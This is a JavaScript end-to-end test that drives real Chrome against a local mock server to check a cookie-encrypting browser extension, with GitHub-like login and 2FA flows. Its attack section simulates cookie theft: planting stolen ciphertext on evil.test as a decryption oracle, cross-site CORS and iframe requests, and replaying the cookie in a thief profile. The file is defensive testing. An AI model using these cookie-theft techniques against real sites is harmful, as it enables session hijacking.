// End-to-end test in real Chrome.
//   npm i --no-save puppeteer-core
//   CHROME_PATH=/path/to/chrome npm run build && npm run test:chrome
//
// Starts a local HTTPS site at https://cookiejar.test (all hostnames are
// mapped to 127.0.0.1), logs in, and checks that:
//   1. the cookie stored in the browser's jar is encrypted,
//   2. the website still receives the original value,
//   3. the encrypted cookie copied into a different browser is useless.
import https from "node:https";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import assert from "node:assert/strict";
import puppeteer from "puppeteer-core";

const CHROME = process.env.CHROME_PATH || "google-chrome";
const EXT = resolve("dist/chrome");
const PORT = Number(process.env.PORT || 443); // rules match https://host/ (default port)
const SECRET = "SECRET-SESSION-123";

// --- self-signed cert ---
const dir = mkdtempSync(join(tmpdir(), "cl-"));
execFileSync("openssl", [
  "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=cookiejar.test",
  "-keyout", join(dir, "k.pem"), "-out", join(dir, "c.pem"),
], { stdio: "ignore" });

let lastTracked = null;

// Stricter GitHub model: the session cookie (_gh_sess) changes on EVERY
// response, the login form's CSRF token is bound to the session, any request
// with a missing session or a duplicated cookie name gets GitHub's "What‽"
// page, and the page fires background requests right after it loads.
let gh2Seq = 0;
const gh2Mfa = new Map(); // session id -> when the phone approves
function githubStrict(req, res, url) {
  const raw = (req.headers.cookie || "").split(/; */).filter(Boolean);
  const names = raw.map((p) => p.slice(0, p.indexOf("=")));
  const dupes = names.filter((n, i) => names.indexOf(n) !== i);
  const ck = {};
  for (const p of raw) { const k = p.slice(0, p.indexOf("=")); if (!(k in ck)) ck[k] = p.slice(p.indexOf("=") + 1); }
  const sid = (ck._gh_sess || "").split(".")[0] || `sid${++gh2Seq}`;
  // Rotate on every response, like GitHub's cookie-store session.
  const out = [`_gh_sess=${sid}.${++gh2Seq}x${"s".repeat(40)}; Path=/; Secure; HttpOnly; SameSite=Lax`];
  const html = (code, b) => { res.statusCode = code; res.setHeader("Set-Cookie", out); res.setHeader("content-type", "text/html"); res.end(b); };
  if (dupes.length) return html(422, `What? duplicate cookies: ${dupes.join(",")}`);
  if (url.pathname === "/login") {
    return html(200, `<form method="post" action="/session"><input type="hidden" name="t" value="${sid}">
      <button id="go">Sign in</button></form>
      <script>for (let i = 0; i < 5; i++) setTimeout(() => fetch("/stats?" + i, { method: "POST" }), i * 40);</script>`);
  }
  if (url.pathname === "/stats") return html(200, "ok");
  if (url.pathname === "/logout") {
    out.push("user_session=; Path=/; Secure; HttpOnly; Max-Age=0");
    return html(200, "signed out");
  }
  if (url.pathname === "/session" && req.method === "POST") {
    let body = "";
    req.on("data", (d) => (body += d));
    req.on("end", () => {
      const token = new URLSearchParams(body).get("t");
      if (!ck._gh_sess || token !== sid) return html(422, `What? csrf (token ${token}, session ${sid})`);
      out.push(`user_session=US-${sid}-${"u".repeat(30)}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`);
      res.statusCode = 302;
      res.setHeader("Location", "/dashboard");
      res.setHeader("Set-Cookie", out);
      res.end();
    });
    return;
  }
  if (url.pathname === "/dashboard") {
    return html(200, ck.user_session?.startsWith(`US-${sid}-`) ? "DASHBOARD" : "SIGNED OUT");
  }
  // GitHub Mobile 2FA: the page polls in the background; the poll that sees
  // the approval signs the user in (new cookies on an XHR response) and the
  // page then navigates on its own, after `delay` ms.
  if (url.pathname === "/mfa") {
    const delay = Number(url.searchParams.get("delay")) || 0;
    gh2Mfa.set(sid, Date.now() + 1500); // "approved on the phone" 1.5 s from now
    return html(200, `<p>Enter 42 in the app</p><script>
      const poll = async () => {
        const r = await (await fetch("/mfa/poll", { method: "POST" })).json();
        if (r.ok) setTimeout(() => { location.href = r.next; }, ${delay});
        else setTimeout(poll, 400);
      };
      poll();</script>`);
  }
  if (url.pathname === "/mfa/poll" && req.method === "POST") {
    const ready = gh2Mfa.get(sid);
    res.setHeader("content-type", "application/json");
    if (!ready || Date.now() < ready) { res.setHeader("Set-Cookie", out); return res.end('{"ok":false}'); }
    gh2Mfa.delete(sid);
    out.push(`user_session=US-${sid}-${"m".repeat(30)}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`);
    out.push(`__Host-user_session_same_site=US-${sid}-${"m".repeat(30)}; Path=/; Secure; HttpOnly; SameSite=Strict; Max-Age=3600`);
    res.setHeader("Set-Cookie", out);
    return res.end('{"ok":true,"next":"/mfa/done"}');
  }
  if (url.pathname === "/mfa/done") {
    const ok = ck.user_session?.startsWith(`US-${sid}-`) &&
      ck["__Host-user_session_same_site"] === ck.user_session;
    return html(ok ? 200 : 404, ok ? "DASHBOARD" : `404 (user_session ${ck.user_session ? "stale" : "missing"})`);
  }
  html(404, "404");
}

// A login flow shaped like GitHub's: a pre-login session cookie, a POST that
// rotates it and sets several new HttpOnly cookies (one __Host- prefixed,
// SameSite=Strict), then an immediate redirect to a page that 404s unless the
// *new* cookies arrive. Page JavaScript also sets a cookie before submitting.
function githubLike(req, res, url) {
  // First occurrence of a name wins, as in Rails/Rack (GitHub), PHP, Go, Express.
  const ck = {};
  for (const p of (req.headers.cookie || "").split(/; */).filter(Boolean)) {
    const k = p.slice(0, p.indexOf("="));
    if (!(k in ck)) ck[k] = p.slice(p.indexOf("=") + 1);
  }
  const html = (b) => { res.setHeader("content-type", "text/html"); res.end(b); };
  const authed = ck._gh_sess === "authed-sess" && ck.user_session === "USER-SESSION-0123456789" &&
    ck["__Host-user_session_same_site"] === "USER-SESSION-0123456789";
  if (url.pathname === "/login") {
    res.setHeader("Set-Cookie", [
      "_gh_sess=anon-sess; Path=/; Secure; HttpOnly; SameSite=Lax",
      "logged_in=no; Path=/; Domain=gh.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600",
    ]);
    return html(`<form method="post" action="/session"><button id="go">Sign in</button></form>
      <script>document.cookie = "tz=Europe%2FLondon; Path=/; Secure";</script>`);
  }
  if (url.pathname === "/session" && req.method === "POST") {
    res.statusCode = 302;
    res.setHeader("Location", "/sessions/two-factor");
    res.setHeader("Set-Cookie", [
      "_gh_sess=authed-sess; Path=/; Secure; HttpOnly; SameSite=Lax",
      "user_session=USER-SESSION-0123456789; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600",
      "__Host-user_session_same_site=USER-SESSION-0123456789; Path=/; Secure; HttpOnly; SameSite=Strict; Max-Age=3600",
      "logged_in=yes; Path=/; Domain=gh.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600",
    ]);
    return res.end();
  }
  if (url.pathname === "/sessions/two-factor") {
    if (process.env.DEBUG_GH) console.log("2FA request cookie:", req.headers.cookie);
    if (!authed || ck.tz !== "Europe%2FLondon") {
      res.statusCode = 404;
      return html(`404 (server saw: ${req.headers.cookie || ""})`);
    }
    if (req.method === "POST") {
      res.statusCode = 302;
      res.setHeader("Location", "/");
      return res.end();
    }
    return html(`<form method="post"><button id="go">Verify</button></form>`);
  }
  if (url.pathname === "/lax") {
    return html(ck.user_session === "USER-SESSION-0123456789" && ck._gh_sess === "authed-sess" ? "LAX OK" : "SIGNED OUT");
  }
  if (url.pathname === "/") {
    return html(authed && ck.logged_in === "yes" ? "DASHBOARD" : `SIGNED OUT (${req.headers.cookie || ""})`);
  }
  res.statusCode = 404;
  res.end("404");
}
const server = https.createServer(
  { key: readFileSync(join(dir, "k.pem")), cert: readFileSync(join(dir, "c.pem")) },
  (req, res) => {
    const url = new URL(req.url, `https://${req.headers.host}`);
    if (url.hostname === "gh.test") return githubLike(req, res, url);
    if (url.hostname === "gh2.test") return githubStrict(req, res, url);
    if (url.pathname === "/track") {
      lastTracked = req.headers.cookie || "";
      // A public, non-credentialed CORS endpoint: any site may read the
      // response, which is only safe if browsers never attach cookies to it.
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.end(req.headers.cookie || "");
    } else if (url.pathname === "/plant") {
      // Attacker's own site sets a cookie whose value it stole from a jar.
      res.setHeader("Set-Cookie",
        `${url.searchParams.get("n")}=${url.searchParams.get("v")}; Path=/; Secure; HttpOnly; SameSite=Lax`);
      res.end("planted");
    } else if (url.pathname === "/frame") {
      res.setHeader("content-type", "text/html");
      res.end('<iframe src="https://cookiejar.test/inner"></iframe>');
    } else if (url.pathname === "/inner") {
      res.setHeader("content-type", "text/html");
      res.end('<script>fetch("/track").then(() => parent.postMessage("done", "*"))</script>');
    } else if (req.url === "/rotate") {
      res.setHeader("Set-Cookie",
        `sid=${SECRET}-v2; Path=/; Domain=cookiejar.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`);
      res.end("rotated");
    } else if (req.url === "/logout") {
      res.setHeader("Set-Cookie",
        "sid=; Path=/; Domain=cookiejar.test; Secure; HttpOnly; Expires=Thu, 01 Jan 1970 00:00:00 GMT");
      res.end("logged out");
    } else if (req.url === "/login") {
      res.setHeader("Set-Cookie", [
        `sid=${SECRET}; Path=/; Domain=cookiejar.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`,
        "theme=dark; Path=/; Max-Age=3600",
        `sso=${SECRET}-sso; Path=/; Secure; HttpOnly; SameSite=None; Max-Age=3600`,
        `adm=${SECRET}-adm; Path=/admin; Domain=cookiejar.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`,
        `brief=${SECRET}-brief; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3`,
      ]);
      res.end("logged in");
    } else {
      res.setHeader("content-type", "text/plain");
      res.end(req.headers.cookie || "");
    }
  }
);
await new Promise((r) => server.listen(PORT, r));

const profile = mkdtempSync(join(tmpdir(), "cl-profile-"));
const launch = (withExt) =>
  puppeteer.launch({
    executablePath: CHROME,
    headless: true,
    pipe: true,
    enableExtensions: withExt ? [EXT] : false,
    userDataDir: withExt ? profile : mkdtempSync(join(tmpdir(), "cl-thief-")),
    args: [
      "--no-sandbox",
      "--ignore-certificate-errors",
      "--no-proxy-server",
      "--host-resolver-rules=MAP * 127.0.0.1",
    ],
  });

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let failed = false;
const check = (label, fn) => {
  try { fn(); console.log("PASS", label); } catch (e) { failed = true; console.log("FAIL", label, "\n ", e.message); }
};

// CookieJar locks new cookies once their site has had no requests for 5 s.
const LOCK_WAIT = 6500;

let browser = await launch(true);
console.log("browser:", await browser.version());
try {
  await sleep(1500); // let the service worker start
  const page = await browser.newPage();
  const echo = async (url) => {
    await page.goto(url);
    return page.evaluate(() => document.body.innerText);
  };

  await page.goto("https://cookiejar.test/login");
  await sleep(LOCK_WAIT); // site quiet -> encrypt -> vault + rules

  const cdp = await page.createCDPSession();
  const { cookies } = await cdp.send("Storage.getCookies");
  // The jar holds only the vault copy (__cj__sid) with ciphertext; the
  // original slot is empty, so no plaintext is stored anywhere.
  check("SameSite=None cookie left alone (used by cross-site sign-in)", () => {
    assert.ok(!cookies.some((c) => c.name === "__cj__sso"));
    assert.equal(cookies.find((c) => c.name === "sso")?.value, `${SECRET}-sso`);
  });
  const sid = cookies.find((c) => c.name === "__cj__sid");
  console.log("jar sid =", sid?.value);
  check("cookie in the jar is encrypted", () => assert.match(sid.value, /^cl2\./));
  check("no plaintext copy left in the jar", () =>
    assert.ok(!cookies.some((c) => c.name !== "sso" && c.value.includes(SECRET))));
  check("non-HttpOnly cookie left alone", () =>
    assert.equal(cookies.find((c) => c.name === "theme").value, "dark"));

  const seen = await echo("https://cookiejar.test/echo");
  console.log("server saw:", seen);
  check("site receives the real value", () => assert.match(seen, new RegExp(`sid=${SECRET}`)));
  check("site still receives other cookies", () => assert.match(seen, /theme=dark/));

  const seenSub = await echo("https://www.cookiejar.test/echo");
  check("subdomain receives the real value", () => assert.match(seenSub, new RegExp(`sid=${SECRET}`)));

  const seenJs = await page.evaluate(() => fetch("/echo").then((r) => r.text()));
  check("fetch() from the page receives the real value", () =>
    assert.match(seenJs, new RegExp(`sid=${SECRET}`)));

  // Cookie paths match on "/" boundaries.
  const adm = await echo("https://cookiejar.test/admin/x");
  const notAdm = await echo("https://cookiejar.test/administrator");
  check("Path=/admin cookie sent to /admin/x", () => assert.match(adm, /adm=SECRET/));
  check("Path=/admin cookie not sent to /administrator", () => assert.doesNotMatch(notAdm, /adm=/));

  // Same-site link navigation (initiator www.cookiejar.test -> cookiejar.test).
  await page.goto("https://www.cookiejar.test/echo");
  await Promise.all([
    page.waitForNavigation(),
    page.evaluate(() => { location.href = "https://cookiejar.test/echo"; }),
  ]);
  const seenNav = await page.evaluate(() => document.body.innerText);
  check("same-site navigation receives the real value", () =>
    assert.match(seenNav, new RegExp(`sid=${SECRET}`)));

  // Cross-site link navigation: Lax cookie is sent (top-level GET).
  await page.goto("https://evil.test/echo");
  await Promise.all([
    page.waitForNavigation(),
    page.evaluate(() => { location.href = "https://cookiejar.test/echo"; }),
  ]);
  const seenXNav = await page.evaluate(() => document.body.innerText);
  check("cross-site link to the site still logs in (SameSite=Lax)", () =>
    assert.match(seenXNav, new RegExp(`sid=${SECRET}`)));

  // Cross-site request from another site: a SameSite=Lax cookie must NOT be sent.
  await page.goto("https://evil.test/echo");
  lastTracked = null;
  await page.evaluate(() => new Promise((r) => {
    const img = new Image(); img.onload = img.onerror = r; img.src = "https://cookiejar.test/track";
  }));
  console.log("cross-site image request sent:", lastTracked);
  check("SameSite=Lax respected for cross-site subrequests", () =>
    assert.doesNotMatch(lastTracked ?? "", /sid=/));

  // GitHub-style login: cookies rotate and a redirect follows at once.
  {
    await page.goto("https://gh.test/login");
    await sleep(LOCK_WAIT); // the pre-login session cookie gets locked
    await Promise.all([page.waitForNavigation(), page.click("#go")]);
    const step1 = await page.evaluate(() => document.body.innerText);
    console.log("after sign-in POST:", step1.slice(0, 200));
    check("login POST + immediate redirect reaches the 2FA page", () =>
      assert.match(step1, /Verify/));
    await Promise.all([page.waitForNavigation(), page.click("#go")]).catch(() => {});
    const step2 = await page.evaluate(() => document.body.innerText);
    check("signed in after the 2FA redirect", () => assert.equal(step2, "DASHBOARD"));
    await sleep(LOCK_WAIT);
    const { cookies: ghJar } = await cdp.send("Storage.getCookies");
    const us = ghJar.find((c) => c.name === "__cj__user_session" && c.domain === "gh.test");
    check("new session cookie is locked after login", () => assert.match(us?.value ?? "", /^cl2\./));
    // Same-site navigation: every cookie, SameSite=Strict included.
    await page.goto("https://gh.test/login-page-placeholder");
    await Promise.all([
      page.waitForNavigation(),
      page.evaluate(() => { location.href = "https://gh.test/"; }),
    ]);
    const again = await page.evaluate(() => document.body.innerText);
    console.log("next visit:", again);
    check("dashboard loads after cookies are locked", () => assert.equal(again, "DASHBOARD"));
    // Typed URL / bookmark: Lax session cookie still signs you in.
    await page.goto("https://gh.test/lax");
    const typed = await page.evaluate(() => document.body.innerText);
    check("typed URL still signed in (Lax session cookie)", () => assert.equal(typed, "LAX OK"));
  }

  // Stricter GitHub model, submitting at different moments after load.
  for (const wait of [0, 150, 600, 2500]) {
    await page.goto("https://gh2.test/logout");
    await page.goto("https://gh2.test/login");
    await sleep(wait);
    await Promise.all([page.waitForNavigation(), page.click("#go")]);
    const t = await page.evaluate(() => document.body.innerText);
    console.log(`gh2 sign-in after ${wait} ms:`, t.slice(0, 120));
    check(`sign-in with a session cookie that changes on every response (submit after ${wait} ms)`,
      () => assert.equal(t, "DASHBOARD"));
  }

  // GitHub Mobile 2FA: signed in by a background poll, then the page moves on
  // by itself. Covers the moments around CookieJar locking the new cookies.
  for (const delay of [0, 300, 900, 1100, 1300, 1600, 2500]) {
    await page.goto("https://gh2.test/logout");
    await page.goto(`https://gh2.test/mfa?delay=${delay}`);
    await page.waitForFunction(() => location.pathname === "/mfa/done", { timeout: 15000 });
    await page.waitForFunction(() => document.body?.innerText, { timeout: 5000 });
    const t = await page.evaluate(() => document.body.innerText);
    console.log(`gh2 mobile 2FA, page moves on after ${delay} ms:`, t.slice(0, 120));
    check(`mobile 2FA sign-in, redirect ${delay} ms after approval`, () => assert.equal(t, "DASHBOARD"));
  }

  // --- attacks ---------------------------------------------------------
  // 1. Decryption oracle: an attacker who stole the encrypted jar plants the
  //    stolen value as a cookie on their own site. The extension must not
  //    decrypt it and hand the plaintext to the attacker's server.
  {
    const { cookies: jar } = await cdp.send("Storage.getCookies");
    const stolen = jar.find((c) => c.name === "__cj__sid").value;
    await page.goto(`https://evil.test/plant?n=sid&v=${encodeURIComponent(stolen)}`);
    await page.goto(`https://evil.test/plant?n=__cj__sid&v=${encodeURIComponent(stolen)}`);
    await sleep(2000);
    lastTracked = null;
    await page.goto("https://evil.test/track");
    console.log("attacker site received:", lastTracked);
    check("stolen ciphertext planted on another site is not decrypted there", () =>
      assert.doesNotMatch(lastTracked ?? "", new RegExp(SECRET)));
  }

  // 2. Non-credentialed cross-site fetch (default fetch mode, readable via
  //    Access-Control-Allow-Origin: *) must not carry cookies.
  {
    await page.goto("https://evil.test/echo");
    const read = await page.evaluate(() =>
      fetch("https://cookiejar.test/track").then((r) => r.text()).catch((e) => String(e)));
    console.log("attacker read via CORS:", read);
    check("cross-site fetch without credentials gets no cookies", () =>
      assert.doesNotMatch(read, new RegExp(SECRET)));
  }

  // 3. Site framed by another site: its own requests are cross-site for
  //    SameSite purposes, so the Lax session cookie must not be sent.
  {
    lastTracked = null;
    await page.goto("https://evil.test/frame");
    await page.evaluate(() => new Promise((r) => {
      addEventListener("message", r); setTimeout(r, 3000);
    }));
    console.log("framed request sent:", lastTracked);
    check("SameSite=Lax respected inside a cross-site iframe", () =>
      assert.doesNotMatch(lastTracked ?? "", new RegExp(`sid=${SECRET}`)));
  }

  // 4. A cookie past its expiry must stop being sent.
  {
    await sleep(3500);
    const later = await echo("https://cookiejar.test/echo");
    check("expired cookie is no longer sent", () => assert.doesNotMatch(later, /brief=/));
  }

  // Server rotates the session cookie.
  await page.goto("https://cookiejar.test/rotate");
  await sleep(2000);
  const rotated = await echo("https://cookiejar.test/echo");
  check("rotated cookie reaches the site", () => assert.match(rotated, new RegExp(`sid=${SECRET}-v2(;|$)`)));

  // Attacker: copy the jar's cookie into a different browser profile.
  const thief = await launch(false);
  try {
    const tp = await thief.newPage();
    const tcdp = await tp.createCDPSession();
    await tcdp.send("Network.setCookie", {
      name: "__cj__sid", value: sid.value, domain: ".cookiejar.test", path: "/__cookiejar__/", secure: true, httpOnly: true,
    });
    await tp.goto("https://cookiejar.test/echo");
    const thiefSeen = await tp.evaluate(() => document.body.innerText);
    console.log("server saw from thief:", thiefSeen);
    check("stolen cookie is useless elsewhere", () => assert.doesNotMatch(thiefSeen, new RegExp(SECRET)));
  } finally {
    await thief.close();
  }
  // Restart the browser: key must persist and rules must be rebuilt.
  await browser.close();
  browser = await launch(true);
  await sleep(1500);
  const p2 = await browser.newPage();
  await p2.goto("https://cookiejar.test/echo");
  const afterRestart = await p2.evaluate(() => document.body.innerText);
  console.log("after restart server saw:", afterRestart);
  check("still logged in after browser restart", () =>
    assert.match(afterRestart, new RegExp(`sid=${SECRET}-v2(;|$)`)));

  // Logout deletes the cookie.
  await p2.goto("https://cookiejar.test/logout");
  await p2.goto("https://cookiejar.test/echo");
  const afterLogout = await p2.evaluate(() => document.body.innerText);
  console.log("after logout server saw:", afterLogout);
  check("logout clears the cookie", () => assert.doesNotMatch(afterLogout, /sid=/));
} finally {
  await browser.close();
  server.close();
}
process.exit(failed ? 1 : 0);
